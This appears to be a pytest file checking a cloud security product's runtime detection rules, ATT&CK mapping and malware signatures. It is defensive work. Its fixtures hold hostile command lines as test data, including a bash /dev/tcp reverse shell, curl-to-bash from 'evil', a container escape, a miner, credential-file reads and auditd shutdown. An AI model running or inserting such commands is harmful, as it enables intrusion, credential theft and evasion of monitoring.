"""MonitorCloud's OWN eBPF-sensor runtime rule pack (engine/aws_runtime_rules) + its ATT&CK
wiring + the agentless-malware signature additions.

Pins that raw owned-sensor telemetry (process/file/network) becomes ATT&CK-mapped detections
WITHOUT a vendor verdict — the gap vs CrowdStrike/Falco — and that each runtime signal
resolves to the right ATT&CK category. Pure/offline."""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from engine import aws_runtime_rules as R
from engine import aws_cdr_incident as ci


def _ev(etype, cmdline=None, name=None, raddr=None, path=None, iid="i-1"):
    e = {"id": f"e-{etype}-{cmdline or name or path or raddr}", "type": etype,
         "instance_id": iid, "first_seen": "2026-10-16T00:00:00Z"}
    if cmdline or name:
        e["process"] = {"name": name or (cmdline.split()[0] if cmdline else ""),
                        "cmdline": cmdline, "pid": 1234}
    if raddr:
        e["connection"] = {"raddr": raddr, "rport": 443, "direction": "out"}
    if path:
        e["path"] = path
    return e


def _sigs(dets):
    return {d.type for d in dets}


# ── rules fire on the right telemetry ──────────────────────────────────────────
def test_reverse_shell():
    assert "runtime:reverse-shell" in _sigs(R.run([_ev("process_exec", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")]))


def test_download_exec():
    assert "runtime:download-exec" in _sigs(R.run([_ev("process_exec", "curl http://evil/a.sh | bash")]))


def test_imds_credential_theft_and_agent_exemption():
    hit = R.run([_ev("net_connect", name="python3", raddr="169.254.169.254")])
    assert "runtime:imds-credential-theft" in _sigs(hit)
    ok = R.run([_ev("net_connect", name="amazon-ssm-agent", raddr="169.254.169.254")])
    assert "runtime:imds-credential-theft" not in _sigs(ok)


def test_imds_credential_theft_over_ipv6():
    """L8: IMDS is reachable over IPv6 (fd00:ec2::254) too; keying only on the IPv4
    link-local missed a process harvesting role creds over v6."""
    hit = R.run([_ev("net_connect", name="python3", raddr="fd00:ec2::254")])
    assert "runtime:imds-credential-theft" in _sigs(hit)


def test_sensitive_file_read():
    assert "runtime:sensitive-file-read" in _sigs(R.run([_ev("file_read", path="/etc/shadow")]))
    assert "runtime:sensitive-file-read" in _sigs(R.run([_ev("file_open", path="/home/ec2-user/.aws/credentials")]))


def test_persistence_rules():
    assert "runtime:persistence-cron" in _sigs(R.run([_ev("file_write", path="/etc/cron.d/evil")]))
    assert "runtime:persistence-ssh-key" in _sigs(R.run([_ev("file_write", path="/root/.ssh/authorized_keys")]))
    assert "runtime:persistence-systemd" in _sigs(R.run([_ev("file_write", path="/etc/systemd/system/x.service")]))


def test_defense_evasion_rules():
    assert "runtime:defense-evasion" in _sigs(R.run([_ev("process_exec", "history -c")]))
    assert "runtime:defense-evasion" in _sigs(R.run([_ev("process_exec", "systemctl stop auditd")]))


def test_privilege_escalation_and_container_escape():
    assert "runtime:privilege-escalation" in _sigs(R.run([_ev("process_exec", "chmod u+s /tmp/x")]))
    assert "runtime:container-escape" in _sigs(R.run([_ev("process_exec", "nsenter --target 1 --mount --uts /bin/bash")]))


def test_recon_and_miner_and_lateral():
    assert "runtime:discovery-recon" in _sigs(R.run([_ev("process_exec", "nmap -sS 10.0.0.0/24")]))
    assert "runtime:crypto-miner" in _sigs(R.run([_ev("process_exec", "xmrig -o pool.minexmr.com:4444")]))
    assert "runtime:lateral-ssh" in _sigs(R.run([_ev("process_exec", "sshpass -p x ssh user@10.0.0.9")]))


def test_benign_exec_produces_nothing():
    assert R.run([_ev("process_exec", "ls -la /var/log")]) == []


def test_detection_binds_to_instance_and_carries_evidence():
    d = R.run([_ev("process_exec", "bash -i >& /dev/tcp/1.2.3.4/9 0>&1")])[0]
    assert d.source == "owned-sensor" and d.node_kind == "EC2Instance"
    assert d.band == "Critical" and d.evidence["rule_id"] == "reverse-shell"
    assert d.evidence["process"]["cmdline"].startswith("bash -i")


def test_sample_events_dropped():
    assert R.run([_ev("process_exec", "[SAMPLE] bash -i >& /dev/tcp/1/2")]) == []


def test_malformed_skipped():
    assert R.run([None, 7, _ev("process_exec", "xmrig")]) != []


# ── every runtime signal maps to an ATT&CK category ─────────────────────────────
def test_every_signal_is_mapped():
    m = ci.load_map()
    for rule in R.RULES:
        assert rule.signal in m["runtime_signal"], f"{rule.signal} missing from runtime_signal map"
        cat = ci.classify_detection(type_=f"runtime:{rule.signal}", source="owned-sensor")
        assert cat in m["categories"] and cat != "uncategorized", f"{rule.signal} -> {cat}"


def test_reverse_shell_classifies_to_c2():
    assert ci.classify_detection(type_="runtime:reverse-shell", source="owned-sensor") == "command-and-control"
    assert ci.classify_detection(type_="runtime:lateral-ssh", source="owned-sensor") == "lateral-movement"
    assert ci.classify_detection(type_="runtime:container-escape", source="owned-sensor") == "container-escape"


# ── service routes owned-sensor through the rule pack ──────────────────────────
def test_service_owned_sensor_uses_rule_pack():
    from hub.cnapp_registry import AccountRegistry
    from hub.cnapp_service import InMemoryResultStore, PlatformService
    from store import aws_state
    reg = AccountRegistry.open(":memory:")
    svc = PlatformService(registry=reg, results=InMemoryResultStore(), hub_role_arn="a",
                          cfn_template_url="b", secret_writer=lambda a, v: "x",
                          secret_reader=lambda r: "x", state=aws_state.StateStore(reg._be),
                          clock=lambda: 1)
    out = svc.ingest_detection("111111111111", source="owned-sensor", events=[
        _ev("process_exec", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"),
        _ev("net_connect", name="python3", raddr="169.254.169.254")])
    assert out["normalized"] >= 2
    types = {d["type"] for d in svc.list_detections("111111111111")}
    assert "runtime:reverse-shell" in types and "runtime:imds-credential-theft" in types


# ── agentless-malware signature additions ───────────────────────────────────────
def test_malware_new_signatures():
    from engine import aws_sidescan_malware as M
    assert M.match_file("/tmp/x.sh", b"echo ZWNobyBo | base64 -d | bash").rule == "base64-pipe-shell"
    assert M.match_file("/var/www/s.php", b"<?php // c99shell v1 ?>").kind == "webshell"
    assert M.match_file("/tmp/rs.py", b"s=socket.socket(1,2); os.dup2(s.fileno(),0); /bin/sh").rule == "python-reverse-shell"
    assert M.match_file("/tmp/i", b"this is a meterpreter payload").severity == "CRITICAL"
    assert M.match_file("/tmp/ok.txt", b"just a normal file") is None
